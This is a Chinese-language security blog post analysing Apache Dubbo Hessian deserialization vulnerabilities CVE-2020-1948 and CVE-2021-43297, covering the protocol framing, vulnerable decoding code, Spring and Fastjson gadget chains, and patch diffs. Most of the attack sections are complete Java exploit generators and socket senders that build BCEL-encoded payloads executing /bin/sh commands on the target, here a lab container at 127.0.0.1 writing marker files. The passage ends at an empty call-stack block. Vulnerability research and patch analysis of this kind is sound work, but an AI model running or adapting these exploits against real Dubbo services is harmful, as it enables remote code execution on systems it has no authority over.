---
title: Dubbo 反序列化漏洞了解分析
slug: dubbo-hessian-deserialization
description:
date: 2026-12-26T13:18:00+08:00
lastmod: 2026-12-26T13:18:00+08:00
categories:
  - Research
tags:
  - Dubbo
  - Java反序列化
  - Hessian
---
## TL;DR

最近有一场分享会，就是说的 Dubbo 的一些 CVE 在实际的影响利用，我看了很多，有很多文章、CVE，我和 Gemini 挑出来了三个比较有代表性，用处比较多的 CVE 了解，学习看看。

## 0x01 Dubbo 协议与默认依赖

Dubbo 协议固定 16 字节头加序列化体。

| 偏移 | 长度 | 字段        | 说明                                                         |
| ---- | ---- | ----------- | ------------------------------------------------------------ |
| 0    | 2    | Magic       | 固定 `0xda 0xbb`                                             |
| 2    | 1    | Flag        | bit7 请求，bit6 2Way，bit5 事件，bit0–4 序列化 ID（Hessian2 为 `2`），请求通常为 `0xc2` |
| 3    | 1    | Status      | 请求端填 `0`                                                 |
| 4    | 8    | Request ID  | 8 字节大端 `long`                                            |
| 12   | 4    | Data Length | 4 字节大端 `int`                                             |

Hessian2 body 依次写出 `dubboVersion`、`path`、`version`、`methodName`、`parameterTypesDesc` 五个 UTF 字段，随后是参数和 `attachments`；CVE-2020-1948 需要伪造不存在的服务名与任意 `desc`，CVE-2021-43297 需要把非字符串对象塞进 `path` 字段位置，两者都要按协议格式手动组帧，CVE-2023-23638 走合法的 `raw.return` 与 `nativejava` 泛化调用，直接使用 `ReferenceConfig<GenericService>` 通过注册中心发现服务，默认传递依赖如下。

| 组件                               | 2.7.6                       | 2.7.11                      | 3.1.5                       | 来源                         |
| ---------------------------------- | --------------------------- | --------------------------- | --------------------------- | ---------------------------- |
| `hessian-lite`                     | 3.2.6                       | 3.2.8                       | 3.2.13                      | 内嵌在 `dubbo-<version>.jar` |
| `spring-aop` / `beans` / `context` | 4.3.16.RELEASE              | 5.2.8.RELEASE               | 5.2.20.RELEASE              | `dubbo` 传递                 |
| `fastjson`                         | 不存在                      | 1.2.70                      | 1.2.83                      | `dubbo` 传递                 |
| `fastjson2`                        | 不存在                      | 不存在                      | 2.0.23                      | `dubbo` 传递                 |
| `javassist`                        | 3.20.0-GA                   | 3.23.1-GA                   | 3.28.0-GA                   | `dubbo` 传递                 |
| `curator-x-discovery`              | 4.0.1                       | 4.0.1                       | 4.2.0                       | Provider POM 直接声明        |
| `zookeeper`                        | 3.4.13                      | 3.4.13                      | 3.4.14                      | Provider POM 直接声明        |
| `netty-all` / `netty`              | 4.1.25.Final / 3.10.6.Final | 4.1.51.Final / 3.10.6.Final | 4.1.72.Final / 3.10.6.Final | `dubbo` / `zookeeper` 传递   |

3.1.5 使用默认 `metadata-type=local` 即可正常上报 `MetadataReport`，`register-mode=interface` 仅用于避免独立部署时 `ServiceInstance` 未注册导致的 `Service not registered`，与反序列化链无关，其余配置保持默认；复现环境由 Docker Compose 启动，三个版本各自运行在独立的 ZooKeeper、Provider 和 Consumer 容器中。

## 0x02 CVE-2020-1948

### 2.1 影响版本

- Dubbo 2.5.x 全版本
- Dubbo 2.6.0–2.6.7，建议升至 2.6.9
- Dubbo 2.7.0–2.7.6，2.7.7 为原始补丁，因 CVE-2020-11995 需升至 2.7.8

### 2.2 漏洞分析

`DecodeableRpcInvocation.decode()` 在解析参数前先查表匹配真实方法，如果 `path` 或 `methodName` 不存在，`pts` 为空数组，直接回退使用报文里的 `desc` 反序列化参数。

```java
String desc = in.readUTF();
setParameterTypesDesc(desc);
ServiceDescriptor serviceDescriptor = ApplicationModel.getServiceRepository().lookupService(path);
Class<?>[] pts = DubboCodec.EMPTY_CLASS_ARRAY;
if (serviceDescriptor != null) {
    MethodDescriptor methodDescriptor = serviceDescriptor.getMethod(getMethodName(), desc);
    if (methodDescriptor != null) {
        pts = methodDescriptor.getParameterClasses();
    }
}
if (pts == DubboCodec.EMPTY_CLASS_ARRAY) {
    pts = ReflectUtils.desc2classArray(desc);
}
args = new Object[pts.length];
for (int i = 0; i < args.length; i++) {
    args[i] = in.readObject(pts[i]);
}
```

2.7.6 默认不带 Fastjson，默认依赖中的 Spring 4.3.16 配合 JDK 8u201 内置 BCEL `ClassLoader` 即可闭合调用链，而 JDK 8u251+ 及 JDK 9+ 已移除该内部类。

```text
HashMap.put
  -> AbstractPointcutAdvisor.equals()
    -> AbstractBeanFactoryPointcutAdvisor.getAdvice()
      -> StaticListableBeanFactory.isSingleton("beanName123")
        -> StaticListableBeanFactory.getBean("beanName123", Advice.class)
          -> PropertyPathFactoryBean.getObject()
            -> java.beans.Expression.getValue()
              -> java.beans.Beans.instantiate(BCEL ClassLoader, "$$BCEL$$...")
```

### 2.3 利用与 payload

- 把 `path` 和 `methodName` 设为不存在的值，`desc` 设为 `Ljava/lang/Object;`，触发对象放在参数位。
- `java.beans.Expression` 按 `target`、`methodName`、`arguments` 写出，省略 `value` 字段，使其在 `getValue()` 时进入反射调用。
- `Cve20201948Generator` 重写 Hessian 序列化工厂。遇到 `WriteReplaceSerializer` 时回退为 `UnsafeSerializer`，避免 `writeReplace()` 改写对象图。`ShadowExpressionSerializer` 把私有数据载体写成 `java.beans.Expression` 的类名和字段布局。
- `HashMap` 在构造端直接写入底层 `Node` 数组，避免提前触发 `equals()`。目标端 `MapDeserializer.doReadMap()` 调用 `HashMap.put()` 时，两个 `pointcut` 为空的 Advisor 发生桶冲突并进入 `getAdvice()`，从 `StaticListableBeanFactory` 取出 `PropertyPathFactoryBean`，再读取 `Expression.value`。

CVE-2020-1948 只有两个类，`Cve20201948Generator` 负责 BCEL 编码和 Hessian body 生成，命令执行类 `Marker` 直接内嵌在生成器中；`Cve20201948Sender` 负责组帧和 Socket 发送。

```java
import com.sun.org.apache.bcel.internal.classfile.Utility;
import com.caucho.hessian.io.AbstractHessianOutput;
import com.caucho.hessian.io.AbstractSerializer;
import com.caucho.hessian.io.Hessian2Output;
import com.caucho.hessian.io.HessianProtocolException;
import com.caucho.hessian.io.Serializer;
import com.caucho.hessian.io.SerializerFactory;
import com.caucho.hessian.io.UnsafeSerializer;
import com.caucho.hessian.io.WriteReplaceSerializer;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import org.springframework.aop.support.DefaultPointcutAdvisor;
import org.springframework.beans.factory.config.PropertyPathFactoryBean;
import org.springframework.beans.factory.support.StaticListableBeanFactory;
import org.springframework.cache.interceptor.BeanFactoryCacheOperationSourceAdvisor;

import java.beans.Beans;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.lang.reflect.Array;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;

public final class Cve20201948Generator {
    public static byte[] buildCve20201948(String bcelClassName) throws Exception {
        Object triggerMap = buildTrigger(bcelClassName);
        ByteArrayOutputStream body = new ByteArrayOutputStream();
        Hessian2Output out = newOut(body);
        out.writeString("2.0.2");
        out.writeString("lab.legacy.NoSuchService");
        out.writeString("1.0.0");
        out.writeString("x");
        out.writeString("Ljava/lang/Object;");
        out.writeObject(triggerMap);
        out.flushBuffer();
        out.close();
        return body.toByteArray();
    }


    public static void main(String[] args) throws Exception {
        byte[] classBytes = readResource("/Cve20201948Generator$Marker.class");
        String bcelClassName = "$$BCEL$$" + Utility.encode(classBytes, true);
        byte[] body = buildCve20201948(bcelClassName);
        Files.write(Paths.get("cve-2020-1948.body"), body);
        System.out.println("[+] wrote cve-2020-1948.body bytes=" + body.length);
    }

    private static byte[] readResource(String name) throws Exception {
        try (InputStream in = Cve20201948Generator.class.getResourceAsStream(name)) {
            if (in == null) {
                throw new IllegalStateException("resource not found: " + name);
            }
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buffer = new byte[8192];
            int n;
            while ((n = in.read(buffer)) != -1) {
                out.write(buffer, 0, n);
            }
            return out.toByteArray();
        }
    }


    private static Object buildTrigger(String bcelClassName) throws Exception {
        ShadowExpression expression = new ShadowExpression(
                new Beans(), "instantiate", new Object[]{newShadowBcelClassLoader(), bcelClassName});

        StaticListableBeanFactory beanFactory = new StaticListableBeanFactory();
        beanFactory.addBean("expr", expression);
        PropertyPathFactoryBean propertyAccessor = new PropertyPathFactoryBean();
        propertyAccessor.setTargetBeanName("expr");
        propertyAccessor.setPropertyPath("value");
        propertyAccessor.setBeanFactory(beanFactory);
        propertyAccessor.setBeanName("beanName123");
        beanFactory.addBean("beanName123", propertyAccessor);

        BeanFactoryCacheOperationSourceAdvisor configured = new BeanFactoryCacheOperationSourceAdvisor();
        configured.setBeanFactory(beanFactory);
        configured.setAdviceBeanName("beanName123");
        setField(configured, "pointcut", null);
        setField(configured, "cacheOperationSource", null);

        DefaultPointcutAdvisor first = new DefaultPointcutAdvisor();
        setFieldQuietly(first, "pointcut", null);
        setFieldQuietly(first, "advice", null);
        return mapWithAdvisorOrder(first, configured);
    }

    private static Hessian2Output newOut(ByteArrayOutputStream body) throws IOException {
        Hessian2Output out = new Hessian2Output(body);
        SerializerFactory sf = new NoWriteReplaceSerializerFactory();
        sf.setAllowNonSerializable(true);
        out.setSerializerFactory(sf);
        return out;
    }

    private static Object newShadowBcelClassLoader() throws Exception {
        ClassPool pool = new ClassPool(true);
        CtClass cc = pool.makeClass("com.sun.org.apache.bcel.internal.util.ClassLoader");
        CtConstructor ctor = new CtConstructor(new CtClass[0], cc);
        ctor.setBody("{}");
        cc.addConstructor(ctor);
        byte[] bytes = cc.toBytecode();
        Class<?> shadow = new ShadowClassLoader(Cve20201948Generator.class.getClassLoader())
                .define("com.sun.org.apache.bcel.internal.util.ClassLoader", bytes);
        return shadow.getDeclaredConstructor().newInstance();
    }

    private static HashMap<Object, Object> mapWithAdvisorOrder(Object first, Object second) throws Exception {
        HashMap<Object, Object> map = new HashMap<Object, Object>();
        Class<?> nodeClass = Class.forName("java.util.HashMap$Node");
        Constructor<?> nodeCtor = nodeClass.getDeclaredConstructor(
                int.class, Object.class, Object.class, nodeClass);
        nodeCtor.setAccessible(true);
        Object n1 = nodeCtor.newInstance(0, first, "w", null);
        Object n2 = nodeCtor.newInstance(0, second, "v", null);
        Object table = Array.newInstance(nodeClass, 2);
        Array.set(table, 0, n1);
        Array.set(table, 1, n2);
        setField(map, "table", table);
        setField(map, "size", 2);
        setField(map, "threshold", 2);
        return map;
    }

    private static Field findField(Class<?> type, String name) throws NoSuchFieldException {
        for (Class<?> c = type; c != null; c = c.getSuperclass()) {
            try {
                return c.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
            }
        }
        throw new NoSuchFieldException(name);
    }

    private static void setField(Object target, String name, Object value) throws Exception {
        Field field = findField(target.getClass(), name);
        field.setAccessible(true);
        field.set(target, value);
    }

    private static void setFieldQuietly(Object target, String name, Object value) {
        try {
            setField(target, name, value);
        } catch (Exception ignored) {
        }
    }

    private static final class ShadowClassLoader extends ClassLoader {
        private ShadowClassLoader(ClassLoader parent) {
            super(parent);
        }

        private Class<?> define(String name, byte[] bytes) {
            return defineClass(name, bytes, 0, bytes.length);
        }
    }

    private static final class NoWriteReplaceSerializerFactory extends SerializerFactory {
        @Override
        public Serializer getObjectSerializer(Class cl) throws HessianProtocolException {
            if (cl == ShadowExpression.class) {
                return new ShadowExpressionSerializer();
            }
            return super.getObjectSerializer(cl);
        }

        @Override
        public Serializer getSerializer(Class cl) throws HessianProtocolException {
            if (cl == ShadowExpression.class) {
                return new ShadowExpressionSerializer();
            }
            Serializer serializer = super.getSerializer(cl);
            if (serializer instanceof WriteReplaceSerializer) {
                return UnsafeSerializer.create(cl);
            }
            return serializer;
        }
    }

    private static final class ShadowExpression {
        private final Object target;
        private final String methodName;
        private final Object[] arguments;

        private ShadowExpression(Object target, String methodName, Object[] arguments) {
            this.target = target;
            this.methodName = methodName;
            this.arguments = arguments;
        }
    }

    private static final class ShadowExpressionSerializer extends AbstractSerializer {
        @Override
        public void writeObject(Object obj, AbstractHessianOutput out) throws IOException {
            if (out.addRef(obj)) {
                return;
            }
            ShadowExpression expression = (ShadowExpression) obj;
            int ref = out.writeObjectBegin("java.beans.Expression");
            if (ref < -1) {
                out.writeString("target");
                out.writeObject(expression.target);
                out.writeString("methodName");
                out.writeObject(expression.methodName);
                out.writeString("arguments");
                out.writeObject(expression.arguments);
                out.writeMapEnd();
            } else {
                if (ref == -1) {
                    out.writeClassFieldLength(3);
                    out.writeString("target");
                    out.writeString("methodName");
                    out.writeString("arguments");
                    out.writeObjectBegin("java.beans.Expression");
                }
                out.writeObject(expression.target);
                out.writeObject(expression.methodName);
                out.writeObject(expression.arguments);
            }
        }
    }

public static class Marker {
    static {
        try {
            String marker = System.getenv("PWN_MARKER");
            String nonce = System.getenv("PWN_NONCE");
            if (marker == null || marker.isEmpty() || nonce == null || nonce.isEmpty()) {
                throw new IllegalStateException("PWN_MARKER and PWN_NONCE must be set inside the target container");
            }
            String command = "umask 022; { id; date -u '+%Y-%m-%dT%H:%M:%SZ'; echo pid=$$; } > "
                    + quote(marker + ".id")
                    + "; printf '%s\\n' " + quote(nonce) + " > " + quote(marker);
            Process process = new ProcessBuilder("/bin/sh", "-c", command)
                    .redirectErrorStream(true)
                    .start();
            process.waitFor();
        } catch (Throwable t) {
            t.printStackTrace(System.out);
        }
    }

    private static String quote(String value) {
        return "'" + value.replace("'", "'\\''") + "'";
    }
}

}
```

```java
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.nio.file.Files;
import java.nio.file.Paths;

public final class Cve20201948Sender {
    public static void main(String[] args) throws Exception {
        String host = "127.0.0.1";
        int port = 20880;
        byte[] body = Files.readAllBytes(Paths.get("cve-2020-1948.body"));
        byte[] frame = buildFrame(body);
        try (Socket socket = new Socket()) {
            socket.connect(new InetSocketAddress(host, port), 5000);
            OutputStream out = socket.getOutputStream();
            out.write(frame);
            out.flush();
        }
        System.out.println("[+] sent CVE-2020-1948 body=" + body.length + " to " + host + ":" + port);
    }

    private static byte[] buildFrame(byte[] body) {
        byte[] frame = new byte[16 + body.length];
        frame[0] = (byte) 0xda;
        frame[1] = (byte) 0xbb;
        frame[2] = (byte) 0xc2;
        long id = 1L;
        for (int i = 11; i >= 4; i--) {
            frame[i] = (byte) (id & 0xff);
            id >>>= 8;
        }
        int len = body.length;
        frame[12] = (byte) (len >>> 24);
        frame[13] = (byte) (len >>> 16);
        frame[14] = (byte) (len >>> 8);
        frame[15] = (byte) len;
        System.arraycopy(body, 0, frame, 16, body.length);
        return frame;
    }
}
```

完整的 Java 调用栈如下

```text
java.lang.Exception: STACK_PROBE_BCEL
	at $$BCEL$$$l$8b$I$A$A$A$A$A$A$...$L$b7$88$3eM$K$C$A$A.<clinit>(StackProbe.java:3)
	at sun.reflect.NativeConstructorAccessorImpl.newInstance0(Native Method)
	at sun.reflect.NativeConstructorAccessorImpl.newInstance(NativeConstructorAccessorImpl.java:62)
	at sun.reflect.DelegatingConstructorAccessorImpl.newInstance(DelegatingConstructorAccessorImpl.java:45)
	at java.lang.reflect.Constructor.newInstance(Constructor.java:423)
	at java.lang.Class.newInstance(Class.java:442)
	at java.beans.Beans.instantiate(Beans.java:229)
	at java.beans.Beans.instantiate(Beans.java:77)
	at sun.reflect.NativeMethodAccessorImpl.invoke0(Native Method)
	at sun.reflect.NativeMethodAccessorImpl.invoke(NativeMethodAccessorImpl.java:62)
	at sun.reflect.DelegatingMethodAccessorImpl.invoke(DelegatingMethodAccessorImpl.java:43)
	at java.lang.reflect.Method.invoke(Method.java:498)
	at sun.reflect.misc.Trampoline.invoke(MethodUtil.java:71)
	at sun.reflect.NativeMethodAccessorImpl.invoke0(Native Method)
	at sun.reflect.NativeMethodAccessorImpl.invoke(NativeMethodAccessorImpl.java:62)
	at sun.reflect.DelegatingMethodAccessorImpl.invoke(DelegatingMethodAccessorImpl.java:43)
	at java.lang.reflect.Method.invoke(Method.java:498)
	at sun.reflect.misc.MethodUtil.invoke(MethodUtil.java:275)
	at java.beans.Statement.invokeInternal(Statement.java:292)
	at java.beans.Statement.access$000(Statement.java:58)
	at java.beans.Statement$2.run(Statement.java:185)
	at java.security.AccessController.doPrivileged(Native Method)
	at java.beans.Statement.invoke(Statement.java:182)
	at java.beans.Expression.getValue(Expression.java:155)
	at sun.reflect.NativeMethodAccessorImpl.invoke0(Native Method)
	at sun.reflect.NativeMethodAccessorImpl.invoke(NativeMethodAccessorImpl.java:62)
	at sun.reflect.DelegatingMethodAccessorImpl.invoke(DelegatingMethodAccessorImpl.java:43)
	at java.lang.reflect.Method.invoke(Method.java:498)
	at org.springframework.beans.BeanWrapperImpl$BeanPropertyHandler.getValue(BeanWrapperImpl.java:315)
	at org.springframework.beans.AbstractNestablePropertyAccessor.getPropertyValue(AbstractNestablePropertyAccessor.java:634)
	at org.springframework.beans.AbstractNestablePropertyAccessor.getPropertyValue(AbstractNestablePropertyAccessor.java:622)
	at org.springframework.beans.factory.config.PropertyPathFactoryBean.getObject(PropertyPathFactoryBean.java:211)
	at org.springframework.beans.factory.support.StaticListableBeanFactory.getBean(StaticListableBeanFactory.java:123)
	at org.springframework.beans.factory.support.StaticListableBeanFactory.isSingleton(StaticListableBeanFactory.java:183)
	at org.springframework.aop.support.AbstractBeanFactoryPointcutAdvisor.getAdvice(AbstractBeanFactoryPointcutAdvisor.java:107)
	at org.springframework.aop.support.AbstractPointcutAdvisor.equals(AbstractPointcutAdvisor.java:74)
	at java.util.HashMap.putVal(HashMap.java:635)
	at java.util.HashMap.put(HashMap.java:612)
	at com.alibaba.com.caucho.hessian.io.MapDeserializer.doReadMap(MapDeserializer.java:145)
	at com.alibaba.com.caucho.hessian.io.MapDeserializer.readMap(MapDeserializer.java:126)
	at com.alibaba.com.caucho.hessian.io.Hessian2Input.readObject(Hessian2Input.java:2703)
	at com.alibaba.com.caucho.hessian.io.Hessian2Input.readObject(Hessian2Input.java:2278)
	at com.alibaba.com.caucho.hessian.io.Hessian2Input.readObject(Hessian2Input.java:2080)
	at com.alibaba.com.caucho.hessian.io.Hessian2Input.readObject(Hessian2Input.java:2074)
	at org.apache.dubbo.common.serialize.hessian2.Hessian2ObjectInput.readObject(Hessian2ObjectInput.java:92)
	at org.apache.dubbo.rpc.protocol.dubbo.DecodeableRpcInvocation.decode(DecodeableRpcInvocation.java:139)
	at org.apache.dubbo.rpc.protocol.dubbo.DecodeableRpcInvocation.decode(DecodeableRpcInvocation.java:79)
	at org.apache.dubbo.remoting.transport.DecodeHandler.decode(DecodeHandler.java:57)
	at org.apache.dubbo.remoting.transport.DecodeHandler.received(DecodeHandler.java:44)
	at org.apache.dubbo.remoting.transport.dispatcher.ChannelEventRunnable.run(ChannelEventRunnable.java:57)
	at java.util.concurrent.ThreadPoolExecutor.runWorker(ThreadPoolExecutor.java:1149)
	at java.util.concurrent.ThreadPoolExecutor$Worker.run(ThreadPoolExecutor.java:624)
	at java.lang.Thread.run(Thread.java:748)

```

### 2.4 补丁分析

2.7.7 的原始修复在找不到方法时拒绝对非 generic/echo 请求继续反序列化，commit `04fc3ce4cc87`。

```diff
--- a/dubbo-rpc/dubbo-rpc-dubbo/src/main/java/org/apache/dubbo/rpc/protocol/dubbo/DecodeableRpcInvocation.java
+++ b/dubbo-rpc/dubbo-rpc-dubbo/src/main/java/org/apache/dubbo/rpc/protocol/dubbo/DecodeableRpcInvocation.java
                 if (pts == DubboCodec.EMPTY_CLASS_ARRAY) {
+                    if (!RpcUtils.isGenericCall(path, getMethodName()) && !RpcUtils.isEcho(path, getMethodName())) {
+                        throw new IllegalArgumentException("Service not found:" + path + ", " + getMethodName());
+                    }
                     pts = ReflectUtils.desc2classArray(desc);
                 }
```

当时未校验 `desc`，方法名换成 `$invoke` 配任意 `desc` 即可绕过，即 CVE-2020-11995；commit `5ad186fa874d` 改为校验精确的 `parameterTypesDesc`，后续 `$echo` 在 GHSL-2021-034 中仍可配合任意 `Object` 参数绕过，直到 Hessian 引入黑白名单。

```diff
--- a/dubbo-rpc/dubbo-rpc-api/src/main/java/org/apache/dubbo/rpc/support/RpcUtils.java
+++ b/dubbo-rpc/dubbo-rpc-api/src/main/java/org/apache/dubbo/rpc/support/RpcUtils.java
-    public static boolean isGenericCall(String path, String method) {
-        return $INVOKE.equals(method) || $INVOKE_ASYNC.equals(method);
+    public static boolean isGenericCall(String parameterTypesDesc, String method) {
+        return ($INVOKE.equals(method) || $INVOKE_ASYNC.equals(method)) && GENERIC_PARAMETER_DESC.equals(parameterTypesDesc);
     }
-    public static boolean isEcho(String path, String method) {
-        return $ECHO.equals(method);
+    public static boolean isEcho(String parameterTypesDesc, String method) {
+        return $ECHO.equals(method) && $ECHO_PARAMETER_DESC.equals(parameterTypesDesc);
     }
```

```diff
--- a/dubbo-rpc/dubbo-rpc-dubbo/src/main/java/org/apache/dubbo/rpc/protocol/dubbo/DecodeableRpcInvocation.java
+++ b/dubbo-rpc/dubbo-rpc-dubbo/src/main/java/org/apache/dubbo/rpc/protocol/dubbo/DecodeableRpcInvocation.java
                 if (pts == DubboCodec.EMPTY_CLASS_ARRAY) {
-                    if (!RpcUtils.isGenericCall(path, getMethodName()) && !RpcUtils.isEcho(path, getMethodName())) {
+                    if (!RpcUtils.isGenericCall(desc, getMethodName()) && !RpcUtils.isEcho(desc, getMethodName())) {
                         throw new IllegalArgumentException("Service not found:" + path + ", " + getMethodName());
                     }
                     pts = ReflectUtils.desc2classArray(desc);
```

该报文在 2.7.11 上会于 `DecodeableRpcInvocation.decode` 第 146 行直接拦截，抛出 `Service not found`，不会进入参数反序列化。

## 0x03 CVE-2021-43297

### 3.1 影响版本

- Dubbo 2.6.0–2.6.11，修复于 2.6.12
- Dubbo 2.7.0–2.7.14，修复于 2.7.15
- Dubbo 3.0.0–3.0.4，修复于 3.0.5

对应内置 `hessian-lite <= 3.2.11`，3.2.12 修复。

### 3.2 漏洞分析

`Hessian2Input.readString()` 读到非字符串标记时进入 `expect()` 构造报错信息，其中 `"(" + obj + ")"` 会隐式调用 `obj.toString()`，这玩意其实就是 hessian2 反序列化的 sink；把装有 `Expression` 的 Fastjson `JSONArray` 直接放在第 2 个 UTF 字段 `path` 的位置，在查表校验 Service/Method 之前就会触发。

```java
// Hessian2Input.readString()
default:
    throw expect("string", tag);
```

```java
// Hessian2Input.expect()
protected IOException expect(String expect, int ch) throws IOException {
    if (ch < 0)
        return error("expected " + expect + " at end of file");
    else {
        _offset--;
        try {
            Object obj = readObject();
            if (obj != null) {
                return error("expected " + expect
                        + " at 0x" + Integer.toHexString(ch & 0xff)
                        + " " + obj.getClass().getName() + " (" + obj + ")");
            } else
                return error("expected " + expect
                        + " at 0x" + Integer.toHexString(ch & 0xff) + " null");
        } catch (IOException e) {
            log.log(Level.FINE, e.toString(), e);
            return error("expected " + expect
                    + " at 0x" + Integer.toHexString(ch & 0xff));
        }
    }
}
```

```text
DecodeableRpcInvocation.decode (readUTF)
  -> Hessian2Input.readString -> expect
    -> "(" + obj + ")" -> obj.toString()
      -> Fastjson JSONArray.toString() (1.2.70)
        -> java.beans.Expression.getValue()
          -> java.beans.Beans.instantiate(BCEL ClassLoader, "$$BCEL$$...")
```

### 3.3 利用与 payload

CVE-2021-43297 同样只有两个类，`Cve202143297Generator` 内嵌命令执行类 `Marker` 并生成 Hessian body，`Cve202143297Sender` 负责组帧和发送。

```java
import com.sun.org.apache.bcel.internal.classfile.Utility;
import com.alibaba.fastjson.JSONArray;
import com.caucho.hessian.io.AbstractHessianOutput;
import com.caucho.hessian.io.AbstractSerializer;
import com.caucho.hessian.io.Hessian2Output;
import com.caucho.hessian.io.HessianProtocolException;
import com.caucho.hessian.io.Serializer;
import com.caucho.hessian.io.SerializerFactory;
import com.caucho.hessian.io.UnsafeSerializer;
import com.caucho.hessian.io.WriteReplaceSerializer;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;

import java.beans.Beans;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.nio.file.Files;
import java.nio.file.Paths;

public final class Cve202143297Generator {
    public static byte[] buildCve202143297(String bcelClassName) throws Exception {
        Object triggerArray = buildTrigger(bcelClassName);
        ByteArrayOutputStream body = new ByteArrayOutputStream();
        Hessian2Output out = newOut(body);
        out.writeString("2.0.2");
        out.writeObject(triggerArray);
        out.flushBuffer();
        out.close();
        return body.toByteArray();
    }


    public static void main(String[] args) throws Exception {
        byte[] classBytes = readResource("/Cve202143297Generator$Marker.class");
        String bcelClassName = "$$BCEL$$" + Utility.encode(classBytes, true);
        byte[] body = buildCve202143297(bcelClassName);
        Files.write(Paths.get("cve-2021-43297.body"), body);
        System.out.println("[+] wrote cve-2021-43297.body bytes=" + body.length);
    }

    private static byte[] readResource(String name) throws Exception {
        try (InputStream in = Cve202143297Generator.class.getResourceAsStream(name)) {
            if (in == null) {
                throw new IllegalStateException("resource not found: " + name);
            }
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buffer = new byte[8192];
            int n;
            while ((n = in.read(buffer)) != -1) {
                out.write(buffer, 0, n);
            }
            return out.toByteArray();
        }
    }


    private static Object buildTrigger(String bcelClassName) throws Exception {
        ShadowExpression expression = new ShadowExpression(
                new Beans(), "instantiate", new Object[]{newShadowBcelClassLoader(), bcelClassName});
        JSONArray array = new JSONArray();
        array.add(expression);
        return array;
    }

    private static Hessian2Output newOut(ByteArrayOutputStream body) throws IOException {
        Hessian2Output out = new Hessian2Output(body);
        SerializerFactory sf = new NoWriteReplaceSerializerFactory();
        sf.setAllowNonSerializable(true);
        out.setSerializerFactory(sf);
        return out;
    }

    private static Object newShadowBcelClassLoader() throws Exception {
        ClassPool pool = new ClassPool(true);
        CtClass cc = pool.makeClass("com.sun.org.apache.bcel.internal.util.ClassLoader");
        CtConstructor ctor = new CtConstructor(new CtClass[0], cc);
        ctor.setBody("{}");
        cc.addConstructor(ctor);
        byte[] bytes = cc.toBytecode();
        Class<?> shadow = new ShadowClassLoader(Cve202143297Generator.class.getClassLoader())
                .define("com.sun.org.apache.bcel.internal.util.ClassLoader", bytes);
        return shadow.getDeclaredConstructor().newInstance();
    }

    private static final class ShadowClassLoader extends ClassLoader {
        private ShadowClassLoader(ClassLoader parent) {
            super(parent);
        }

        private Class<?> define(String name, byte[] bytes) {
            return defineClass(name, bytes, 0, bytes.length);
        }
    }

    private static final class NoWriteReplaceSerializerFactory extends SerializerFactory {
        @Override
        public Serializer getObjectSerializer(Class cl) throws HessianProtocolException {
            if (cl == ShadowExpression.class) {
                return new ShadowExpressionSerializer();
            }
            return super.getObjectSerializer(cl);
        }

        @Override
        public Serializer getSerializer(Class cl) throws HessianProtocolException {
            if (cl == ShadowExpression.class) {
                return new ShadowExpressionSerializer();
            }
            Serializer serializer = super.getSerializer(cl);
            if (serializer instanceof WriteReplaceSerializer) {
                return UnsafeSerializer.create(cl);
            }
            return serializer;
        }
    }

    private static final class ShadowExpression {
        private final Object target;
        private final String methodName;
        private final Object[] arguments;

        private ShadowExpression(Object target, String methodName, Object[] arguments) {
            this.target = target;
            this.methodName = methodName;
            this.arguments = arguments;
        }
    }

    private static final class ShadowExpressionSerializer extends AbstractSerializer {
        @Override
        public void writeObject(Object obj, AbstractHessianOutput out) throws IOException {
            if (out.addRef(obj)) {
                return;
            }
            ShadowExpression expression = (ShadowExpression) obj;
            int ref = out.writeObjectBegin("java.beans.Expression");
            if (ref < -1) {
                out.writeString("target");
                out.writeObject(expression.target);
                out.writeString("methodName");
                out.writeObject(expression.methodName);
                out.writeString("arguments");
                out.writeObject(expression.arguments);
                out.writeMapEnd();
            } else {
                if (ref == -1) {
                    out.writeClassFieldLength(3);
                    out.writeString("target");
                    out.writeString("methodName");
                    out.writeString("arguments");
                    out.writeObjectBegin("java.beans.Expression");
                }
                out.writeObject(expression.target);
                out.writeObject(expression.methodName);
                out.writeObject(expression.arguments);
            }
        }
    }

public static class Marker {
    static {
        try {
            String marker = System.getenv("PWN_MARKER");
            String nonce = System.getenv("PWN_NONCE");
            if (marker == null || marker.isEmpty() || nonce == null || nonce.isEmpty()) {
                throw new IllegalStateException("PWN_MARKER and PWN_NONCE must be set inside the target container");
            }
            String command = "umask 022; { id; date -u '+%Y-%m-%dT%H:%M:%SZ'; echo pid=$$; } > "
                    + quote(marker + ".id")
                    + "; printf '%s\\n' " + quote(nonce) + " > " + quote(marker);
            Process process = new ProcessBuilder("/bin/sh", "-c", command)
                    .redirectErrorStream(true)
                    .start();
            process.waitFor();
        } catch (Throwable t) {
            t.printStackTrace(System.out);
        }
    }

    private static String quote(String value) {
        return "'" + value.replace("'", "'\\''") + "'";
    }
}

}
```

```java
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.nio.file.Files;
import java.nio.file.Paths;

public final class Cve202143297Sender {
    public static void main(String[] args) throws Exception {
        String host = "127.0.0.1";
        int port = 20880;
        byte[] body = Files.readAllBytes(Paths.get("cve-2021-43297.body"));
        byte[] frame = buildFrame(body);
        try (Socket socket = new Socket()) {
            socket.connect(new InetSocketAddress(host, port), 5000);
            OutputStream out = socket.getOutputStream();
            out.write(frame);
            out.flush();
        }
        System.out.println("[+] sent CVE-2021-43297 body=" + body.length + " to " + host + ":" + port);
    }

    private static byte[] buildFrame(byte[] body) {
        byte[] frame = new byte[16 + body.length];
        frame[0] = (byte) 0xda;
        frame[1] = (byte) 0xbb;
        frame[2] = (byte) 0xc2;
        long id = 1L;
        for (int i = 11; i >= 4; i--) {
            frame[i] = (byte) (id & 0xff);
            id >>>= 8;
        }
        int len = body.length;
        frame[12] = (byte) (len >>> 24);
        frame[13] = (byte) (len >>> 16);
        frame[14] = (byte) (len >>> 8);
        frame[15] = (byte) len;
        System.arraycopy(body, 0, frame, 16, body.length);
        return frame;
    }
}
```

完整的 Java 调用栈如下

```text
